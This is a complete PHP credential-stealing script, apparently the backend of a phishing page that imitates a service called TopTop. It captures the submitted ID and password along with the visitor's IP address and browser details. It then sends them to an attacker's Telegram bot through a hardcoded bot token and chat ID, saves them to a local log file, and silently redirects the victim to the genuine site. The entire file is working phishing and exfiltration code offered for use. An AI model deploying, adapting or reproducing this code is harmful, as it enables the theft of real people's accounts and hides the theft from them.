<?php
// === SHADOW GRABBER V99 - FINAL FIXED (USES GET QUERY - WORKS EVERYWHERE) ===

// === غيّر هذه القيم فقط ===
$BOT_TOKEN = "8032161263:AAFt7XQpqRuLQ2-1vjaYDJjv-rkvbSTV5Dc";  // ← توكن البوت
$CHAT_ID   = "5729218031";                              // ← ID الخاص بك

// === جمع البيانات ===
$id   = $_POST['id'] ?? 'غير معروف';
$pass = $_POST['pass'] ?? 'غير معروف';
$ip   = $_SERVER['REMOTE_ADDR'] ?? 'غير معروف';
$ua   = substr($_SERVER['HTTP_USER_AGENT'] ?? 'غير معروف', 0, 100); // اختصار UA
$time = date('Y-m-d H:i:s');

// === رسالة تلغرام (بسيطة بدون Markdown لتجنب الأخطاء) ===
$message = "حساب TopTop تم سرقته!\n";
$message .= "ID: " . $id . "\n";
$message .= "كلمة السر: " . $pass . "\n";
$message .= "IP: " . $ip . "\n";
$message .= "الجهاز: " . $ua . "\n";
$message .= "الوقت: " . $time;

// === إرسال عبر GET (file_get_contents مع urlencode - يعمل إذا allow_url_fopen = On) ===
$url = "https://api.telegram.org/bot" . $BOT_TOKEN . "/sendMessage?chat_id=" . $CHAT_ID . "&text=" . urlencode($message);

// فحص إذا file_get_contents متاح
if (ini_get('allow_url_fopen')) {
    $result = file_get_contents($url);
    // تحقق من النتيجة (اختياري للديبغ)
    // error_log("Telegram Result: " . $result);
} else {
    // بديل: إذا محظور، احفظ في ملف وأرسل يدويًا
    file_put_contents('pending_send.txt', $message . "\n---\n", FILE_APPEND);
}

// === حفظ محلي دائمًا ===
$log = "[" . $time . "] ID: " . $id . " | PASS: " . $pass . " | IP: " . $ip . "\n";
file_put_contents('data.txt', $log, FILE_APPEND | LOCK_EX);

// === توجيه ===
header("Location: https://toptop.net/");
exit;
?>